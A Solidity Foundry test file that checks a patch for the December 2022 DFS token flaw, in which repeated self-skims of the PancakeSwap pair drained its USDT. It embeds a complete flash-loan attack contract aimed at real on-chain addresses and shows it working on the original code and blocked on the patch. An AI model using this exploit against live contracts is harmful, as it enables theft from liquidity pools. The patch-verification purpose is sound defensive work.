// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DFS (Dec 2022) skim self-loop drain.
//
// The fix (patch/fix.diff): DFS._transfer debits the sender in an `else` branch when the
// PancakeSwap pair is on either side of the transfer but no fee is taken. Before, that
// path credited the recipient without ever debiting the sender, so `pair.skim(pair)`
// grew the pair's DFS balance by the full excess on every call.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-12-DFS_exp --match-path test/DFS_patch.sol -vv

interface IDFS {
    function takeFee() external view returns (bool);
    function exclusiveFromFee(address) external view returns (bool);
    function pair() external view returns (address);
    function destroyAddress() external view returns (address);
}

IPancakePair constant PATCH_USDT_CCDS_LP = IPancakePair(0x2B948B5D3EBe9F463B29280FC03eBcB82db1072F);
IPancakePair constant PATCH_DFS_USDT_LP = IPancakePair(0x4B02D85E086809eB7AF4E791103Bc4cde83480D1);
address constant PATCH_USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant PATCH_DFS = 0x2B806e6D78D8111dd09C58943B9855910baDe005;

/// The DeFiHackLabs attack from test/DFS_exp.sol (`Exploit.harvest` / `pancakeCall`),
/// logging removed, so it can run against both versions.
contract DFSAttack {
    uint256 borrowamount;

    function harvest() public {
        borrowamount = IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP));
        PATCH_USDT_CCDS_LP.swap(borrowamount, 0, address(this), "0");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata data) public {
        if (keccak256(data) != keccak256("0")) return;
        IERC20(PATCH_USDT).transfer(address(PATCH_DFS_USDT_LP), borrowamount);

        (uint256 reserve0beforeswap,,) = PATCH_DFS_USDT_LP.getReserves();
        uint256 swapamount = reserve0beforeswap * 499 / 1000;
        PATCH_DFS_USDT_LP.swap(swapamount, 0, address(this), new bytes(1));
        PATCH_DFS_USDT_LP.sync();

        uint256 dfstransferamount = IERC20(PATCH_DFS).balanceOf(address(this));
        IERC20(PATCH_DFS).transfer(address(PATCH_DFS_USDT_LP), dfstransferamount * 98 / 100);
        for (uint256 i = 0; i < 12; i++) {
            PATCH_DFS_USDT_LP.skim(address(PATCH_DFS_USDT_LP));
        }
        PATCH_DFS_USDT_LP.skim(address(this));

        uint256 txamount = IERC20(PATCH_DFS).balanceOf(address(this));
        IERC20(PATCH_DFS).transfer(address(PATCH_DFS_USDT_LP), txamount * 95 / 100);

        uint256 dfslpusdtamount = IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP));
        PATCH_DFS_USDT_LP.swap(0, dfslpusdtamount * 999 / 1000, address(this), new bytes(1));
        uint256 paybackfee = borrowamount * 1005 / 1000;
        bool suc = IERC20(PATCH_USDT).transfer(address(PATCH_USDT_CCDS_LP), paybackfee);
        require(suc, "[INFO]  Flashloan[1] payback failed ");
    }
}

contract DFSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2b806e6d78d8111dd09c58943b9855910bade005.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 24_349_821);
        vm.label(address(PATCH_DFS_USDT_LP), "DFS_USDT_LP");
        vm.label(address(PATCH_USDT_CCDS_LP), "USDT_CCDS_LP");
        vm.label(PATCH_USDT, "USDT");
        vm.label(PATCH_DFS, "DFS");
    }

    function _applyPatch() internal {
        vm.etch(PATCH_DFS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at this test contract's
    /// first CREATE address (the original test/DFS_exp.sol hits CreateCollision there).
    function _deployAttack() internal returns (DFSAttack) {
        return new DFSAttack{salt: bytes32(uint256(0xdf5))}();
    }

    function _logConfig() internal {
        emit log_named_string("DFS takeFee", IDFS(PATCH_DFS).takeFee() ? "true" : "false");
        emit log_named_string(
            "DFS exclusiveFromFee[pair]",
            IDFS(PATCH_DFS).exclusiveFromFee(address(PATCH_DFS_USDT_LP)) ? "true" : "false"
        );
    }

    /// Control: on the original code the skim self-loop mints DFS and drains the pair's USDT.
    function test_vulnerable_skimLoopDrainsPair() public {
        _logConfig();
        uint256 pairUsdtBefore = IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP));
        DFSAttack attack = _deployAttack();
        attack.harvest();
        uint256 profit = IERC20(PATCH_USDT).balanceOf(address(attack));
        uint256 pairUsdtAfter = IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", pairUsdtAfter, 18);
        assertGt(profit, 1_400 ether, "vulnerable DFS should let the attacker drain the pair");
        assertLt(pairUsdtAfter, pairUsdtBefore / 100, "pair USDT should be drained");
    }

    /// The patched DFS: the same attack reverts in the final swap (Diffusion: K) because the
    /// skim loop no longer conjures DFS; the pair keeps its USDT and DFS.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP));
        uint256 pairDfsBefore = IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP));
        DFSAttack attack = _deployAttack();
        vm.expectRevert(bytes("Diffusion: K"));
        attack.harvest();
        emit log_named_decimal_uint("patched: attacker USDT", IERC20(PATCH_USDT).balanceOf(address(attack)), 18);
        emit log_named_decimal_uint(
            "patched: pair USDT after", IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP)), 18
        );
        assertEq(IERC20(PATCH_USDT).balanceOf(address(attack)), 0, "attacker gains nothing");
        assertEq(IERC20(PATCH_USDT).balanceOf(address(PATCH_DFS_USDT_LP)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP)), pairDfsBefore, "pair keeps its DFS");
    }

    /// The patched self-skim is a no-op: the excess stays the same instead of doubling.
    function test_patched_selfSkimIsNoop() public {
        _applyPatch();
        address donor = makeAddr("donor");
        // Give the donor DFS by buying it honestly, then donate part of it to create an excess.
        _buyDfs(donor, 100 ether);
        uint256 donorDfs = IERC20(PATCH_DFS).balanceOf(donor);
        vm.prank(donor);
        IERC20(PATCH_DFS).transfer(address(PATCH_DFS_USDT_LP), donorDfs / 2);

        (uint112 r0,,) = PATCH_DFS_USDT_LP.getReserves();
        uint256 excessBefore = IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP)) - r0;
        assertGt(excessBefore, 0, "donation creates an excess");
        for (uint256 i = 0; i < 12; i++) {
            PATCH_DFS_USDT_LP.skim(address(PATCH_DFS_USDT_LP));
        }
        uint256 excessAfter = IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP)) - r0;
        emit log_named_decimal_uint("patched: excess before skim loop", excessBefore, 18);
        emit log_named_decimal_uint("patched: excess after 12x skim(pair)", excessAfter, 18);
        assertEq(excessAfter, excessBefore, "skim(pair) must not create DFS");
    }

    /// The patched token still trades: an honest buy debits the pair and credits the buyer,
    /// and selling it back returns USDT.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 pairDfsBefore = IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP));
        uint256 out = _buyDfs(alice, 100 ether);
        assertEq(IERC20(PATCH_DFS).balanceOf(alice), out, "alice receives the DFS she bought");
        assertEq(
            IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP)),
            pairDfsBefore - out,
            "the pair is debited exactly what it sends"
        );
        emit log_named_decimal_uint("patched: alice bought DFS for 100 USDT", out, 18);

        // Sell half back.
        uint256 sell = out / 2;
        (uint112 r0, uint112 r1,) = PATCH_DFS_USDT_LP.getReserves();
        vm.prank(alice);
        IERC20(PATCH_DFS).transfer(address(PATCH_DFS_USDT_LP), sell);
        uint256 dfsIn = IERC20(PATCH_DFS).balanceOf(address(PATCH_DFS_USDT_LP)) - r0;
        uint256 usdtOut = _amountOut(dfsIn, r0, r1);
        PATCH_DFS_USDT_LP.swap(0, usdtOut, alice, "");
        emit log_named_decimal_uint("patched: alice sold half back for USDT", usdtOut, 18);
        assertEq(IERC20(PATCH_USDT).balanceOf(alice), usdtOut, "alice receives USDT");
        assertGt(usdtOut, 0);

        // Plain wallet-to-wallet transfer is unchanged.
        address bob = makeAddr("bob");
        uint256 aliceDfs = IERC20(PATCH_DFS).balanceOf(alice);
        vm.prank(alice);
        IERC20(PATCH_DFS).transfer(bob, 1 ether);
        assertEq(IERC20(PATCH_DFS).balanceOf(bob), 1 ether);
        assertEq(IERC20(PATCH_DFS).balanceOf(alice), aliceDfs - 1 ether);
    }

    function _buyDfs(address who, uint256 usdtIn) internal returns (uint256 out) {
        deal(PATCH_USDT, address(this), usdtIn);
        (uint112 r0, uint112 r1,) = PATCH_DFS_USDT_LP.getReserves();
        IERC20(PATCH_USDT).transfer(address(PATCH_DFS_USDT_LP), usdtIn);
        out = _amountOut(usdtIn, r1, r0);
        PATCH_DFS_USDT_LP.swap(out, 0, who, "");
    }

    function _amountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 9975;
        return (amountInWithFee * reserveOut) / (reserveIn * 10000 + amountInWithFee);
    }
}
